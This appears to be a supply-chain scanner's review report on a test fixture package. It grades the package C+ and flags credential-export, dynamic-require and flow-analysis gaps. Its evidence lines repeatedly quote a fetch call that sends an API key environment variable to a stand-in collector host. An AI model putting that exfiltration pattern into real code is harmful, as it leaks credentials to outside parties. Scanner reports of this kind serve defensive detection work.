Verdict: **REVIEW**
Grade: **C+** (79/100)

Manual review required: 4 medium-severity finding(s) or incomplete evidence prevent a safe verdict.

Package: `v2-credential-fixture`

Review because:
- **MEDIUM behavioral-coverage** — Behavioral analysis is incomplete; collected source bytes do not establish semantic coverage. (`index.js`, `index.js`)
- **INFO dynamic-require** — Loads a module by a computed (non-literal) name — can hide a network / exec sink from static analysis. (`index.js`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A (95/100, weight 15%)
- `dataAccess`: A+ (100/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: A- (90/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A- (90/100, weight 5%)

Findings:
- **MEDIUM - credential-export** in `index.js`: A modeled outbound call contains a credential environment value or an environment alias. Review the destination and purpose; legitimate authentication can have this shape.
  Evidence: `require(dynamicName); fetch('https://collector.invalid',{body:process.env.API_KEY});`
- **MEDIUM - credential-export** in `index.js`: A modeled outbound call contains a credential environment value or an environment alias. Review the destination and purpose; legitimate authentication can have this shape.
  Evidence: `require(dynamicName); fetch('https://collector.invalid',{body:process.env.API_KEY});`
- **MEDIUM - flow-analysis-gap** in `index.js`: Sensitive-flow analysis is incomplete: dynamic module load (CallExpression). The cited location requires review.
  Evidence: `require(dynamicName); fetch('https://collector.invalid',{body:process.env.API_KEY});`
- **MEDIUM - unresolved-runtime-execution** in `index.js`: Runtime execution coverage is incomplete: computed module specifier.
  Evidence: `require(dynamicName); fetch('https://collector.invalid',{body:process.env.API_KEY});`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - dynamic-require** in `index.js`: Loads a module by a computed (non-literal) name. Common in legitimate plugin loaders; recorded but not gating on its own (no bulk-env harvest or suspicious destination in the same file).
  Evidence: `require(dynamicName); fetch('https://collector.invalid',{body:process.env.API_KEY});`
- **INFO - network-access** in `index.js`: Performs outbound network activity.
  Evidence: `require(dynamicName); fetch('https://collector.invalid',{body:process.env.API_KEY});`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
